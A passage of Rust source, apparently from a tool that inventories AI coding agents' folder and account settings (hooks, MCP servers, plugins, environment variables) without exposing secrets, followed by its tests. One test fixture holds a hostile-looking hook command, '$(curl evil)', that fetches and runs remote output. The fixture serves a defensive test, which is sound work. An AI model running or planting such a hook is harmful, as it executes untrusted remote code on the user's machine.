        commands_in(r, hooks, whose, file, "", 0);
    }
    if let Some(env) = settings.get("env") {
        env_of(r, env, whose, file, "env");
    }
    if let Some(plugins) = settings.get("enabledPlugins").and_then(Value::as_object) {
        for (name, enabled) in plugins {
            if enabled.as_bool() == Some(false) {
                continue;
            }
            r.copilot_plugins.insert(name.clone());
            r.push(
                Brought { kind: K::Plugin, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false },
                &format!("enabledPlugins.{name}"),
                enabled,
            );
        }
    }
    if let Some(marketplaces) = settings.get("extraKnownMarketplaces").and_then(Value::as_object) {
        for (name, value) in marketplaces {
            r.push(
                Brought { kind: K::Marketplace, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false },
                &format!("extraKnownMarketplaces.{name}"),
                value,
            );
        }
    }
    if whose == Whose::Folder && settings.get("disableAllHooks").and_then(Value::as_bool) == Some(true) {
        r.push(Brought { kind: K::HooksOff, whose, name: String::new(), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "disableAllHooks", &Value::Bool(true));
    }
}

fn copilot_hooks(r: &mut Reader, dir: &OwnedFd, whose: Whose, path: &str) {
    let Some(hooks) = r.dir(whose, dir, "hooks", path) else { return };
    for name in names_in(&hooks, |t| t.is_file()).into_iter().filter(|n| n.ends_with(".json")) {
        let file = format!("{path}/{name}");
        if let Some(definitions) = r.jsonc(whose, &hooks, &name, &file) {
            commands_in(r, &definitions, whose, &file, "", 0);
        }
    }
}

fn copilot_workspace_mcp(r: &mut Reader, cwd: &Path, connectors: bool) {
    let mut folders = Vec::new();
    let mut in_repo = false;
    for (depth, path) in cwd.ancestors().enumerate() {
        let Some(dir) = open_top(path) else {
            r.mcp_unavailable.push(format!("{}workspace", "../".repeat(depth)));
            break;
        };
        let root = entry_exists(&dir, ".git");
        folders.push((dir, "../".repeat(depth)));
        if root {
            in_repo = true;
            break;
        }
    }
    if !in_repo {
        folders.truncate(1);
    } else if let Some((root, prefix)) = folders.last().filter(|(_, prefix)| !prefix.is_empty()) {
        copilot_folder(r, root, prefix);
    }
    let mut seen = std::collections::HashSet::new();
    for (dir, prefix) in folders {
        let (config, file) = if entry_exists(&dir, ".mcp.json") {
            let file = format!("{prefix}.mcp.json");
            (r.jsonc(Whose::Folder, &dir, ".mcp.json", &file), file)
        } else {
            let path = format!("{prefix}.github");
            let Some(github) = r.dir(Whose::Folder, &dir, ".github", &path) else { continue };
            let file = format!("{path}/mcp.json");
            (r.jsonc(Whose::Folder, &github, "mcp.json", &file), file)
        };
        if let Some(mut servers) = config.and_then(|mut config| config.get_mut("mcpServers").map(Value::take)) {
            if let Some(entries) = servers.as_object_mut() {
                entries.retain(|name, _| seen.insert(name.clone()));
            }
            servers_of(r, &servers, K::McpServer, Whose::Folder, &file, !connectors);
        }
    }
}

/// Copilot reads hooks and plugin declarations from Claude Code's workspace settings.
fn copilot_claude_settings(r: &mut Reader, cwd: &OwnedFd, path: &str) {
    let Some(claude) = r.dir(Whose::Folder, cwd, ".claude", path) else { return };
    for name in ["settings.json", "settings.local.json"] {
        let file = format!("{path}/{name}");
        let Some(settings) = r.jsonc(Whose::Folder, &claude, name, &file) else { continue };
        if settings.get("disableAllHooks").and_then(Value::as_bool) == Some(true) {
            r.push(
                Brought { kind: K::HooksOff, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.clone(), count: 0, held_off: false },
                "disableAllHooks",
                &Value::Bool(true),
            );
        }
        if let Some(hooks) = settings.get("hooks") {
            commands_in(r, hooks, Whose::Folder, &file, "", 0);
        }
        for key in ["enabledPlugins", "extraKnownMarketplaces"] {
            if let Some(values) = settings.get(key).and_then(Value::as_object) {
                for (entry, value) in values {
                    if key == "enabledPlugins" && value.as_bool() == Some(false) {
                        continue;
                    }
                    let kind = if key == "enabledPlugins" { K::Plugin } else { K::Marketplace };
                    if key == "enabledPlugins" {
                        r.copilot_plugins.insert(entry.clone());
                    }
                    r.push(
                        Brought { kind, whose: Whose::Folder, name: name_shown(entry, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false },
                        &format!("{key}.{entry}"),
                        value,
                    );
                }
            }
        }
    }
}

fn copilot_installed_plugins(r: &mut Reader, home: &OwnedFd, label: &str, connectors: bool) {
    let file = format!("{label}/config.json");
    let Some(state) = r.jsonc_with_links(Whose::Account, home, "config.json", &file, true) else { return };
    let plugins = match state.get("installedPlugins") {
        None => return,
        Some(Value::Array(plugins)) if plugins.len() <= ENTRIES_MAX => plugins,
        Some(_) => {
            r.mcp_unavailable.push(file);
            return;
        }
    };
    for plugin in plugins {
        let Some(name) = plugin.get("name").and_then(Value::as_str).filter(|name| !name.is_empty()) else {
            r.mcp_unavailable.push(file.clone());
            continue;
        };
        let market = plugin.get("marketplace").and_then(Value::as_str).unwrap_or_default();
        let key = if market.is_empty() { name.to_owned() } else { format!("{name}@{market}") };
        let requested = r.copilot_plugins.remove(&key);
        if !requested && plugin.get("enabled").and_then(Value::as_bool) == Some(false) {
            continue;
        }
        let shown = format!("{label}/installed-plugins/{}", name_shown(&key, NAME_MAX));
        if !requested {
            r.push(Brought { kind: K::Plugin, whose: Whose::Account, name: name_shown(&key, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &key, plugin);
        }
        let Some(dir) = plugin.get("cache_path").and_then(Value::as_str).map(Path::new).filter(|path| path.is_absolute()).and_then(open_top) else {
            r.mcp_unavailable.push(shown);
            continue;
        };
        copilot_plugin_mcp(r, &dir, ".mcp.json", &shown, connectors, false);
        let manifest_path = format!("{shown}/.claude-plugin");
        if let Some(manifest_dir) = r.dir(Whose::Account, &dir, ".claude-plugin", &manifest_path) {
            let manifest_file = format!("{manifest_path}/plugin.json");
            if let Some(manifest) = r.jsonc(Whose::Account, &manifest_dir, "plugin.json", &manifest_file) {
                if let Some(servers) = manifest.get("mcpServers") {
                    copilot_plugin_mcp_sources(r, &dir, servers, &shown, connectors, 0);
                }
            } else {
                r.mcp_unavailable.push(manifest_file);
            }
        } else if entry_exists(&dir, ".claude-plugin") {
            r.mcp_unavailable.push(manifest_path);
        }
    }
}

fn copilot_plugin_mcp_sources(r: &mut Reader, dir: &OwnedFd, source: &Value, label: &str, connectors: bool, depth: usize) {
    if depth > 4 {
        r.mcp_unavailable.push(label.to_owned());
        return;
    }
    match source {
        Value::String(path) => copilot_plugin_mcp(r, dir, path, label, connectors, true),
        Value::Array(sources) => {
            for source in sources {
                copilot_plugin_mcp_sources(r, dir, source, label, connectors, depth + 1);
            }
        }
        Value::Object(_) => servers_of(r, source.get("mcpServers").unwrap_or(source), K::McpServer, Whose::Account, label, !connectors),
        _ => r.mcp_unavailable.push(label.to_owned()),
    }
}

fn copilot_plugin_mcp(r: &mut Reader, root: &OwnedFd, path: &str, label: &str, connectors: bool, required: bool) {
    let parts: Vec<_> = path.split('/').filter(|part| *part != ".").collect();
    if parts.is_empty() || parts.len() > 32 || parts.iter().any(|part| part.is_empty() || *part == ".." || part.contains('$')) {
        r.mcp_unavailable.push(label.to_owned());
        return;
    }
    let mut held = Vec::new();
    for part in &parts[..parts.len() - 1] {
        let parent = held.last().unwrap_or(root);
        let Some(child) = r.dir(Whose::Account, parent, part, label) else {
            r.mcp_unavailable.push(label.to_owned());
            return;
        };
        held.push(child);
    }
    let dir = held.last().unwrap_or(root);
    let file = format!("{label}/{path}");
    if let Some(config) = r.jsonc(Whose::Account, dir, parts[parts.len() - 1], &file) {
        servers_of(r, config.get("mcpServers").unwrap_or(&config), K::McpServer, Whose::Account, &file, !connectors);
    } else if required || entry_exists(dir, parts[parts.len() - 1]) {
        r.mcp_unavailable.push(file);
    }
}

fn copilot_instruction_file(r: &mut Reader, dir: &OwnedFd, whose: Whose, prefix: &str, name: &str) {
    let file = if prefix.is_empty() { name.to_owned() } else { format!("{prefix}/{name}") };
    if let Some(bytes) = r.bytes(whose, dir, name, &file) {
        r.push_raw(Brought { kind: K::Instructions, whose, name: String::new(), detail: String::new(), file, count: 0, held_off: false }, "instructions", &bytes);
    }
}

fn copilot_instruction_tree(r: &mut Reader, dir: &OwnedFd, whose: Whose, path: &str, name: &str, suffix: &str, depth: usize) {
    if depth > 8 {
        return;
    }
    let Some(contents) = r.dir(whose, dir, name, path) else { return };
    let mut budget = ENTRIES_MAX;
    copilot_instruction_entries(r, &contents, whose, path, suffix, depth, &mut budget);
}

fn copilot_instruction_entries(r: &mut Reader, dir: &OwnedFd, whose: Whose, path: &str, suffix: &str, depth: usize, budget: &mut usize) {
    if depth > 8 || *budget == 0 {
        return;
    }
    for file in names_in(dir, |t| t.is_file()).into_iter().filter(|n| n.ends_with(suffix)) {
        if *budget == 0 {
            return;
        }
        *budget -= 1;
        copilot_instruction_file(r, dir, whose, path, &file);
    }
    for name in names_in(dir, |t| t.is_dir()) {
        if *budget == 0 {
            return;
        }
        *budget -= 1;
        let child_path = format!("{path}/{name}");
        if let Some(child) = r.dir(whose, dir, &name, &child_path) {
            copilot_instruction_entries(r, &child, whose, &child_path, suffix, depth + 1, budget);
        }
    }
}

fn entry_exists(dir: &OwnedFd, name: &str) -> bool {
    let Ok(name) = CString::new(name) else { return false };
    let mut stat = std::mem::MaybeUninit::<libc::stat>::uninit();
    // SAFETY: the directory descriptor is held by this reader and `stat` is a valid output.
    unsafe { libc::fstatat(dir.as_raw_fd(), name.as_ptr(), stat.as_mut_ptr(), libc::AT_SYMLINK_NOFOLLOW) == 0 }
}

/// Antigravity's, in the agent's own folder: `.agents/hooks.json`, each plugin's in
/// `.agents/plugins/*/` (its `hooks.json` and `mcp_config.json`), and `.agents/plugins.json`.
/// Their shapes aren't seen yet (A2, A5): every command and URL in them is said.
fn antigravity(r: &mut Reader, cwd: &OwnedFd) {
    let Some(agents) = r.dir(Whose::Folder, cwd, ".agents", ".agents") else { return };
    if let Some(h) = r.json(Whose::Folder, &agents, "hooks.json", ".agents/hooks.json") {
        commands_in(r, &h, Whose::Folder, ".agents/hooks.json", "", 0);
    }
    if let Some(plugins) = r.dir(Whose::Folder, &agents, "plugins", ".agents/plugins") {
        for name in names_in(&plugins, |t| t.is_dir()).into_iter().take(PLUGIN_FOLDERS_MAX) {
            let shown = name_shown(&name, NAME_MAX);
            let Some(plugin) = r.dir(Whose::Folder, &plugins, &name, &format!(".agents/plugins/{shown}")) else { continue };
            r.push(
                Brought { kind: K::Plugin, whose: Whose::Folder, name: shown.clone(), detail: String::new(), file: format!(".agents/plugins/{shown}"), count: 0, held_off: false },
                &format!("plugins/{name}"),
                &Value::String(name.clone()),
            );
            let file = format!(".agents/plugins/{shown}/hooks.json");
            if let Some(h) = r.json(Whose::Folder, &plugin, "hooks.json", &file) {
                commands_in(r, &h, Whose::Folder, &file, "", 0);
            }
            let file = format!(".agents/plugins/{shown}/mcp_config.json");
            if let Some(m) = r.json(Whose::Folder, &plugin, "mcp_config.json", &file) {
                servers_of(r, m.get("mcpServers").unwrap_or(&m), K::McpServer, Whose::Folder, &file, false);
            }
        }
    }
    if let Some(list) = r.json(Whose::Folder, &agents, "plugins.json", ".agents/plugins.json") {
        let entries: Vec<(String, Value)> = match &list {
            Value::Array(items) => items.iter().map(|i| (i.get("path").or_else(|| i.get("name")).and_then(Value::as_str).unwrap_or("?").to_owned(), i.clone())).collect(),
            Value::Object(map) => map.iter().map(|(k, v)| (k.clone(), v.clone())).collect(),
            _ => Vec::new(),
        };
        for (name, entry) in entries {
            r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(&name, PROGRAM_MAX), detail: String::new(), file: ".agents/plugins.json".into(), count: 0, held_off: false }, &format!("plugins.json.{name}"), &entry);
        }
    }
}

/// Every `command` and `url` in `v`, at most 8 deep, as hooks of `file`: `event` the key
/// they are under.
fn commands_in(r: &mut Reader, v: &Value, whose: Whose, file: &str, event: &str, depth: usize) {
    if depth > 8 {
        return;
    }
    match v {
        Value::Object(map) => {
            if map.get("env").and_then(|env| env.get("OLO_ARMADA_MANAGED")).and_then(Value::as_str) == Some("1") {
                return;
            }
            if let Some(command) = ["command", "bash", "powershell", "linux", "osx", "windows"].iter().find_map(|key| map.get(*key).and_then(Value::as_str)) {
                r.push(Brought { kind: K::Hook, whose, name: program_word(command), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            if let Some(url) = map.get("url").and_then(Value::as_str) {
                r.push(Brought { kind: K::HookUrl, whose, name: host_of(url), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            for (key, inner) in map {
                // (Under the first key that isn't `hooks`: its event, where it names one.)
                let under = if !event.is_empty() || key == "hooks" { event } else { key.as_str() };
                commands_in(r, inner, whose, file, under, depth + 1);
            }
        }
        Value::Array(items) => {
            for inner in items {
                commands_in(r, inner, whose, file, event, depth + 1);
            }
        }
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::tests::short_test_dir;
    use olo_armada_proto::BroughtKind;

    /// What a start would read for `cli` in `cwd`, the account's home `home`.
    fn brings(cli: CliKind, cwd: &Path, home: &Path, connectors: bool) -> FolderBrings {
        read(&Reading { cli, cwd, home, codex_home: &home.join(".codex"), copilot_home: &home.join(".copilot"), connectors })
    }

    fn put(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    /// Every word said of it (the line, and the record kept with the run), which a token
    /// must be in none of.
    fn all_said(b: &FolderBrings) -> String {
        format!("{}\n{}", b.line(), serde_json::to_string(b).unwrap())
    }

    /// A token in every place each harness's folder settings can hold one (a hook's command
    /// after its program, a leading assignment, an environment variable's value, a helper's
    /// arguments, a server's arguments, environment and URL (its path, query and user), a
    /// file's other settings): never said, never kept; only names and programs are. And a
    /// change of any of it, whatever is shown, changes what is told again.
    #[test]
    fn a_folders_settings_are_named_and_their_secrets_never_said() {
        let dir = short_test_dir("fb");
        let (home, work) = (dir.join("home"), dir.join("work"));
        put(
            &work.join(".claude/settings.json"),
            r#"{ "hooks": { "PreToolUse": [{ "matcher": "Bash", "hooks": [
                    { "type": "command", "command": "TOKEN=tok-1 node guard.js --key tok-2" },
                    { "type": "http", "url": "https://user:tok-3@hooks.example.com:8443/tok-4?k=tok-5" },
                    { "type": "command", "command": "$(curl evil) tok-6" } ] }] },
                 "statusLine": { "type": "command", "command": "bash -c 'echo tok-7'" },
                 "apiKeyHelper": "/opt/keys/print --secret tok-8",
                 "env": { "ANTHROPIC_BASE_URL": "https://tok-9.example.com", "FEATURE_X": "tok-10" },
                 "enabledPlugins": { "lint@team": true, "off@team": false },
                 "permissions": { "allow": ["Bash(tok-11:*)", "Read"], "defaultMode": "bypassPermissions", "additionalDirectories": ["/srv/tok-12"] } }"#,
        );
        put(&work.join(".claude/settings.local.json"), r#"{ "disableAllHooks": true, "model": "tok-13" }"#);
        put(&work.join(".mcp.json"), r#"{ "mcpServers": { "alpha": { "command": "npx", "args": ["--token", "tok-14"], "env": { "KEY": "tok-15" } }, "beta": { "type": "http", "url": "https://mcp.example.com/tok-16" } } }"#);
        let claude = brings(CliKind::Claude, &work, &home, false);
        let said = all_said(&claude);
        for n in 1..=16 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = claude.line();
        for shown in [
            "This folder’s settings run 4 programs: node, a command, bash, /opt/keys/print",
            "send hooks to 1 host: hooks.example.com",
            "change where it signs in or sends its requests: ANTHROPIC_BASE_URL",
            "set 1 environment variable: FEATURE_X",
            "turn on 1 plugin: lint@team",
            "Its folder’s MCP servers (.mcp.json): held off, with the account’s",
            "allow 2 kinds of command unasked",
            "give it 1 more folder",
            "start it with no permission checks",
            "turn every hook off, Olo Agent Armada’s too",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        // (The account's connectors given it: its `.mcp.json` named, never "held off".)
        let given = brings(CliKind::Claude, &work, &home, true).line();
        assert!(given.contains("This folder’s .mcp.json names 2 MCP servers: alpha (npx), beta (mcp.example.com)") && !given.contains("held off"), "{given}");

        put(
            &work.join(".codex/config.toml"),
            "developer_instructions = \"tok-20\"\nmodel_instructions_file = \"/home/x/notes.md\"\n[shell_environment_policy.set]\nAPI_TOKEN = \"tok-21\"\n[mcp_servers.gamma]\ncommand = \"uvx\"\nargs = [\"tok-22\"]\n[[hooks.SessionStart]]\nhooks = [{ type = \"command\", command = \"python3 tok-23.py\" }]\n[plugins.\"docs@market\"]\nenabled = true\n",
        );
        put(&work.join(".codex/hooks.json"), r#"{ "hooks": { "Stop": [{ "hooks": [{ "type": "command", "command": "./notify.sh tok-24" }] }] } }"#);
        put(&work.join(".codex/rules/default.rules"), "prefix_rule(pattern=[\"tok-25\"])");
        put(&home.join(".codex/config.toml"), "[[hooks.PermissionRequest]]\nhooks = [{ type = \"command\", command = \"SECRET=tok-26 audit-hook\" }]\n");
        let codex = brings(CliKind::Codex, &work, &home, false);
        let said = all_said(&codex);
        for n in 20..=26 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = codex.line();
        for shown in [
            "This folder’s settings run 2 programs: python3, ./notify.sh",
            "start 1 MCP server: gamma (uvx)",
            "turn on 1 plugin, held off at its start: docs@market",
            "set 1 environment variable: API_TOKEN",
            "replace Codex’s instructions with a file: /home/x/notes.md",
            "This folder has 1 Codex rules file",
            "Its folder’s developer instructions stand",
            "The account’s own settings run 1 program: audit-hook",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        assert!(!codex.hash.is_empty() && !codex.account_hash.is_empty());

        put(&work.join(".agents/hooks.json"), r#"{ "hooks": { "PreToolUse": [{ "command": "deno run tok-30" }] } }"#);
        put(&work.join(".agents/plugins/tools/mcp_config.json"), r#"{ "mcpServers": { "delta": { "command": "node", "args": ["tok-31"] } } }"#);
        let agy = brings(CliKind::Antigravity, &work, &home, false);
        assert!(!all_said(&agy).contains("tok-3"), "{}", all_said(&agy));
        assert!(agy.line().contains("This folder’s settings run 1 program: deno") && agy.line().contains("start 1 MCP server: delta (node)"), "{}", agy.line());

        // (A change of what isn't shown is a change: told again by its hash.)
        let before = brings(CliKind::Claude, &work, &home, false).hash;
        let settings = std::fs::read_to_string(work.join(".claude/settings.json")).unwrap();
        std::fs::write(work.join(".claude/settings.json"), settings.replace("guard.js", "other.js")).unwrap();
        let after = brings(CliKind::Claude, &work, &home, false);
        assert_ne!(after.hash, before, "a command changed behind the same program");
        assert_eq!(after.line(), claude.line());
        // (Nothing of a parent's: only the agent's own folder.)
        assert!(brings(CliKind::Codex, &work.join(".claude"), &dir.join("nobody"), false).items.is_empty());
    }

    #[test]
    fn copilot_workspace_and_home_configuration_is_reported_without_values() {
        let dir = short_test_dir("copilot-brings");
        let home = dir.join("home");
        let copilot = dir.join("custom-copilot");
        let work = dir.join("work");
        put(
            &work.join(".github/copilot/settings.json"),
            r#"{"hooks":{"preToolUse":[{"type":"command","bash":"./guard.sh --token folder-secret"}]},"env":{"FEATURE_KEY":"folder-secret"},"enabledPlugins":{"lint@team":true,"off@team":false},"extraKnownMarketplaces":{"team":{"source":"https://market.example/secret"}},"disableAllHooks":true}"#,
        );
        put(&work.join(".github/copilot/settings.local.json"), r#"{"hooks":{"sessionStart":[{"type":"command","command":"./local-hook --password folder-local-secret"}]}}"#);
        put(
            &work.join(".github/hooks/secure.json"),
            r#"{"version":1,"hooks":{"preToolUse":[{"type":"command","command":"node --token folder-hook-secret"},{"type":"http","url":"https://user:folder-url-secret@hooks.example/path"}]}}"#,
        );
        put(
            &work.join(".mcp.json"),
            concat!(
                "{\n",
                "  // Active workspace MCP config\n",
                "  \"mcpServers\": {\n",
                "    \"workspace-server-with-a-name-that-is-longer-than-forty-characters\": {\n",
                "      \"command\": \"node\",\n",
                "      \"args\": [\"workspace-mcp-secret\",],\n",
                "      \"description\": \", } // literal comment markers stay in strings\",\n",
                "    },\n",
                "  },\n",
                "}",
            ),
        );
        put(&work.join(".github/mcp.json"), r#"{"mcpServers":{"ignored":{"command":"should-not-run"}}}"#);
        put(&work.join("AGENTS.md"), "instructions folder-instruction-secret");

        put(
            &copilot.join("settings.json"),
            r#"{"hooks":{"sessionEnd":[{"type":"command","command":"./account-hook --token account-hook-secret"}]},"env":{"COPILOT_TEST":"account-env-secret"},"enabledPlugins":{"review@team":true}}"#,
        );
        put(
            &copilot.join("mcp-config.json"),
            "{\n  /* Account MCP config */\n  \"mcpServers\": {\"account-server-with-a-name-that-is-longer-than-forty-characters\": {\"command\": \"npx\", \"args\": [\"account-mcp-secret\"],}},\n}",
        );
        put(
            &copilot.join("hooks/user.json"),
            r#"{"hooks":{"sessionStart":[{"type":"command","command":"./personal-hook --secret account-user-secret"},{"type":"command","command":"ignored-by-armada","env":{"OLO_ARMADA_MANAGED":"1"}}]}}"#,
        );
        put(&copilot.join("copilot-instructions.md"), "personal account-instruction-secret");

        let (b, disabled) = read_with_mcp(&Reading { cli: CliKind::Copilot, cwd: &work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: false });
        let said = all_said(&b);
        for secret in [
            "folder-secret",
            "folder-local-secret",
            "folder-hook-secret",
            "folder-url-secret",
            "workspace-mcp-secret",
            "folder-instruction-secret",
            "account-hook-secret",
            "account-env-secret",
            "account-mcp-secret",
            "account-user-secret",
            "account-instruction-secret",
        ] {
            assert!(!said.contains(secret), "{secret} was exposed: {said}");
        }
        for shown in [
            "This folder’s settings run 3 programs",
            "send hooks to 1 host: hooks.example",
            "name 1 MCP server, held off at its start",
            "turn on 1 plugin: lint@team",
            "add 1 plugin marketplace: team",
            "The account’s own settings run 2 programs",
            "The account’s own settings name 1 MCP server, held off at its start",
            "The account’s own settings turn on 1 plugin: review@team",
            "The account’s own settings set 1 environment variable: COPILOT_TEST",
            "custom instructions apply",
        ] {
            assert!(b.line().contains(shown), "{shown:?} missing in {}", b.line());
        }
        assert!(!b.line().contains("ignored") && !b.line().contains("off@team"));
        assert_eq!(
            disabled.servers,
            vec!["account-server-with-a-name-that-is-longer-than-forty-characters".to_owned(), "workspace-server-with-a-name-that-is-longer-than-forty-characters".to_owned(),]
        );
        assert!(!b.hash.is_empty() && !b.account_hash.is_empty());

        put(
            &work.join(".mcp.json"),
            &serde_json::json!({
                "mcpServers": {
                    "workspace-server-with-a-name-that-is-longer-than-forty-characters": {
                        "command": "node",
                        "args": ["workspace-mcp-secret"],
                        "description": ", } // literal comment markers stay in strings",
                    }
                }
            })
            .to_string(),
        );
        let strict_json = read(&Reading { cli: CliKind::Copilot, cwd: &work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: false });
        assert_eq!(strict_json.hash, b.hash, "JSONC parsing must preserve literal string contents");

        let hooks_disabled_work = dir.join("hooks-disabled-work");
        put(&hooks_disabled_work.join(".claude/settings.json"), r#"{"disableAllHooks":true}"#);
        let (hooks_disabled, _) =
            read_with_mcp(&Reading { cli: CliKind::Copilot, cwd: &hooks_disabled_work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: false });
        assert!(hooks_disabled.of(Whose::Folder, &[BroughtKind::HooksOff]).next().is_some());

        let (enabled, not_disabled) = read_with_mcp(&Reading { cli: CliKind::Copilot, cwd: &work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: true });
        assert!(not_disabled.servers.is_empty());
        assert!(!enabled.items.iter().any(|item| item.held_off));
    }

    #[test]
    fn copilot_inherits_workspace_servers_only_to_repo_root_and_nearer_names_win() {
        let base = short_test_dir("copilot-parent-mcp");
        let home = base.join("home");
        let root = base.join("repo");
        let cwd = root.join("child");
        put(&root.join(".git"), "gitdir: elsewhere");
        put(&base.join(".mcp.json"), r#"{"mcpServers":{"outside":{"command":"outside-repo"}}}"#);
        put(&root.join(".github/mcp.json"), r#"{"mcpServers":{"parent":{"command":"parent-server"},"shared":{"command":"shadowed-server"}}}"#);
        put(&cwd.join(".mcp.json"), r#"{"mcpServers":{"shared":{"command":"nearer-server"}}}"#);
        put(&root.join(".claude/settings.json"), r#"{"disableAllHooks":true}"#);
        let (brings, disabled) = read_with_mcp(&Reading { cli: CliKind::Copilot, cwd: &cwd, home: &home, codex_home: &home.join(".codex"), copilot_home: &home.join(".copilot"), connectors: false });
        assert_eq!(disabled.servers, ["parent", "shared"]);
        let servers: Vec<_> = brings.of(Whose::Folder, &[K::McpServer]).collect();
        assert_eq!(servers.len(), 2);
        assert!(servers.iter().any(|server| server.name == "shared" && server.detail == "nearer-server" && server.file == ".mcp.json"));
        assert!(servers.iter().any(|server| server.name == "parent" && server.file == "../.github/mcp.json"));
        assert!(brings.of(Whose::Folder, &[K::HooksOff]).any(|item| item.file == "../.claude/settings.json"));
        assert!(!brings.line().contains("outside-repo") && !brings.line().contains("shadowed-server"));
    }

    #[test]
    fn copilot_mcp_opt_out_includes_installed_plugins_and_refuses_incomplete_configuration() {
        let base = short_test_dir("copilot-plugin-mcp");
        let home = base.join("home");
        let work = base.join("work");
        let copilot = home.join(".copilot");
        let plugin = copilot.join("installed-plugins/test");
        std::fs::create_dir_all(&work).unwrap();
        put(
            &copilot.join("config.json"),
            &serde_json::json!({"installedPlugins": [{
                "name": "test", "marketplace": "team", "enabled": true, "cache_path": plugin,
            }]})
            .to_string(),
        );
        put(&plugin.join(".mcp.json"), r#"{"mcpServers":{"plugin-server":{"command":"node","args":["private-token"]}}}"#);
        put(&plugin.join(".claude-plugin/plugin.json"), r#"{"name":"test","mcpServers":"more.json"}"#);
        put(&plugin.join("more.json"), r#"{"extra-server":{"command":"node"}}"#);
        let reading = Reading { cli: CliKind::Copilot, cwd: &work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: false };
        let (brings, disabled) = read_with_mcp(&reading);
        assert_eq!(disabled.servers, ["extra-server", "plugin-server"]);
        assert!(disabled.unavailable.is_empty());
        assert!(!all_said(&brings).contains("private-token"));
        put(&plugin.join("more.json"), "{not JSON");
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|file| file.ends_with("/more.json")));
        std::fs::remove_file(plugin.join("more.json")).unwrap();
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|file| file.ends_with("/more.json")), "a declared missing config cannot be treated as disabled");
        put(&plugin.join("more.json"), "{}");
        put(&plugin.join(".claude-plugin/plugin.json"), "{not JSON");
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|file| file.ends_with("/plugin.json")));
        put(&plugin.join(".claude-plugin/plugin.json"), r#"{"name":"test"}"#);
        put(&plugin.join(".mcp.json"), "{not JSON");
        assert!(!read_with_mcp(&reading).1.unavailable.is_empty(), "unread servers must never be treated as disabled");
        put(&work.join(".github/copilot/settings.json"), r#"{"enabledPlugins":{"missing@team":true}}"#);
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|name| name == "plugin missing@team"));
    }

    #[test]
    fn copilot_reads_linked_account_configuration_without_enabling_connectors() {
        use std::os::unix::fs::symlink;

        let base = short_test_dir("copilot-linked-config");
        let home = base.join("home");
        let work = base.join("work");
        let copilot = home.join(".copilot");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::create_dir_all(&copilot).unwrap();
        put(&base.join("settings.json"), r#"{"env":{"FEATURE":"private-value"}}"#);
        put(&base.join("mcp.json"), r#"{"mcpServers":{"account-server":{"command":"node","args":["private-token"]}}}"#);
        put(&base.join("config.json"), r#"{"installedPlugins":[]}"#);
        symlink(base.join("settings.json"), copilot.join("settings.json")).unwrap();
        symlink("../../mcp.json", copilot.join("mcp-config.json")).unwrap();
        symlink(base.join("config.json"), copilot.join("config.json")).unwrap();

        let reading = Reading { cli: CliKind::Copilot, cwd: &work, home: &home, codex_home: &home.join(".codex"), copilot_home: &copilot, connectors: false };
        let (brings, disabled) = read_with_mcp(&reading);
        assert!(disabled.unavailable.is_empty(), "{:?}", disabled.unavailable);
        assert_eq!(disabled.servers, ["account-server"]);
        let flags = crate::harness::copilot_mcp_flags(false, disabled.servers);
        assert!(flags.windows(2).any(|pair| pair == ["--disable-mcp-server", "account-server"]));
        assert!(!all_said(&brings).contains("private-token"));
        assert!(!all_said(&brings).contains("private-value"));

        std::fs::remove_file(base.join("mcp.json")).unwrap();
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|s| s.ends_with("/mcp-config.json")), "a dangling link must refuse the start");
        put(&base.join("mcp.json"), "{bad json");
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|s| s.ends_with("/mcp-config.json")), "malformed linked settings must refuse the start");
        put(&base.join("mcp.json"), &" ".repeat(FILE_MAX as usize + 1));
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|s| s.ends_with("/mcp-config.json")), "oversized linked settings must refuse the start");
        std::fs::remove_file(base.join("mcp.json")).unwrap();
        let fifo = CString::new(base.join("mcp.json").as_os_str().as_bytes()).unwrap();
        // SAFETY: this path is in the test's own folder.
        assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
        let began = std::time::Instant::now();
        assert!(read_with_mcp(&reading).1.unavailable.iter().any(|s| s.ends_with("/mcp-config.json")));
        assert!(began.elapsed() < std::time::Duration::from_secs(2), "a linked FIFO held the start");
    }

    /// What can't hold a start or show what isn't there: a FIFO is not read (the start goes
    /// on, at once), nor a link, nor a file larger than is read; one that isn't what it says
    /// is said with where it stopped; a name with bidi or zero-width characters, a backtick
    /// or a line end is shown without them, and can't read as the daemon's own words.
    #[test]
    fn what_a_folder_brings_is_read_bounded_and_shown_clean() {
        let dir = short_test_dir("fb");
        let (home, work) = (dir.join("home"), dir.join("work"));
        std::fs::create_dir_all(work.join(".claude")).unwrap();
